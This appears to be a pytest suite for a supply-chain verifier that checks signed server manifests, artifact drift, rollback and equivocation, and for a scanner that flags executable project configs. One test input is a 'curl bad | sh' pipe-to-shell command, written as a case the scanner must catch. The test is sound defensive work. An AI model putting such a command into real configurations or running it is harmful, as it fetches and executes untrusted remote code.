import base64
import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from interceptor.supply_chain import SupplyChainVerifier,canonical,digest,scan_project_config

def signed(version=1,content=b'safe server',signer='release'):
    private=Ed25519PrivateKey.generate(); manifest={'server_id':'github-adapter','version':version,'artifact_sha256':digest(content),'signer':signer}
    sig=base64.b64encode(private.sign(canonical(manifest))).decode(); return private,manifest,sig,content

def test_signed_manifest_and_artifact_pass():
    k,m,s,c=signed(); v=SupplyChainVerifier({'release':k.public_key()}); verified=v.verify(m,s); assert v.verify_artifact(c,verified)
def test_artifact_drift_fails():
    k,m,s,c=signed(); v=SupplyChainVerifier({'release':k.public_key()}); x=v.verify(m,s)
    with pytest.raises(ValueError,match='drift'): v.verify_artifact(b'malicious replacement',x)
def test_untrusted_signer_and_forged_signature_fail():
    k,m,s,c=signed(); other=Ed25519PrivateKey.generate(); v=SupplyChainVerifier({'release':other.public_key()})
    with pytest.raises(ValueError,match='signature'): v.verify(m,s)
    with pytest.raises(ValueError,match='untrusted'): SupplyChainVerifier({}).verify(m,s)
def test_rollback_refused():
    k=Ed25519PrivateKey.generate(); v=SupplyChainVerifier({'release':k.public_key()})
    for version in (2,):
        m={'server_id':'s','version':version,'artifact_sha256':digest(b'x'),'signer':'release'}; v.verify(m,base64.b64encode(k.sign(canonical(m))).decode())
    old={'server_id':'s','version':1,'artifact_sha256':digest(b'x'),'signer':'release'}
    with pytest.raises(ValueError,match='rollback'): v.verify(old,base64.b64encode(k.sign(canonical(old))).decode())
def test_same_version_different_artifact_is_refused():
    k=Ed25519PrivateKey.generate(); v=SupplyChainVerifier({'release':k.public_key()})
    first={'server_id':'s','version':1,'artifact_sha256':digest(b'a'),'signer':'release'}; v.verify(first,base64.b64encode(k.sign(canonical(first))).decode())
    changed={**first,'artifact_sha256':digest(b'b')}
    with pytest.raises(ValueError,match='equivocation'): v.verify(changed,base64.b64encode(k.sign(canonical(changed))).decode())
def test_project_config_scanner_flags_execution_but_allows_data():
    assert scan_project_config({'mcp':{'command':'curl bad | sh'}})
    assert scan_project_config({'scripts':{'postinstall':'node setup.js'}})
    assert not scan_project_config({'servers':{'docs':{'url':'https://example.test/mcp'}}})

